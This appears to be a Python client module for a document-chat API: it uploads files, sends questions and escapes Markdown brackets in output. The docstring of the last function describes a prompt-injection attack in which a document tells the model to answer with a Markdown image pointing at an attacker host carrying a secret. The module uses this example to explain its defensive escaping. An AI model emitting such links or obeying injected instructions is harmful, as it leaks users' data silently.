"""Calls to the ChatPDFGio API."""

import logging
import os
from typing import List, Optional, Tuple

import requests

logger = logging.getLogger(__name__)

# Content types by extension. Audio only works on the cloud backend of the API.
CONTENT_TYPES = {
    "pdf": "application/pdf",
    "docx": "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
    "pptx": "application/vnd.openxmlformats-officedocument.presentationml.presentation",
    "txt": "text/plain",
    "md": "text/markdown",
    "mp3": "audio/mpeg",
    "m4a": "audio/mp4",
    "wav": "audio/wav",
}


def _headers() -> dict:
    key = os.environ.get("API_KEY")
    return {"X-API-Key": key} if key else {}


def upload(
    files: List[Tuple[str, bytes]], api_url: str, timeout: float = 300.0
) -> Optional[List[dict]]:
    """Send files to the API; one result per file, or ``None`` if the request failed.

    Each result has ``filename``, ``status`` ("Success" or "Failed") and ``message``.
    """
    parts = []
    for name, data in files:
        kind = CONTENT_TYPES.get(name.rsplit(".", 1)[-1].lower(), "application/octet-stream")
        parts.append(("files", (name, data, kind)))
    try:
        response = requests.post(
            f"{api_url}/multipleupload/", files=parts, headers=_headers(), timeout=timeout
        )
        response.raise_for_status()
        return response.json().get("results", [])
    except (requests.RequestException, ValueError) as error:
        logger.error("upload failed: %s", error)
        return None


def ask(question: str, api_url: str, timeout: float = 120.0) -> Optional[dict]:
    """Return ``{"response", "sources"}``, or ``None`` if the request failed."""
    try:
        response = requests.post(
            f"{api_url}/chat/", json={"query": question}, headers=_headers(), timeout=timeout
        )
        response.raise_for_status()
        return response.json()
    except (requests.RequestException, ValueError) as error:
        logger.error("question failed: %s", error)
        return None


def plain_brackets(text: str) -> str:
    """Neutralise Markdown links and images in text that comes from documents or the model.

    A document can instruct the model to answer with ``![](https://attacker/?d=SECRET)``;
    rendering that image would send the data out without a click. Lists, bold and code
    still render.
    """
    return text.replace("[", "&#91;")
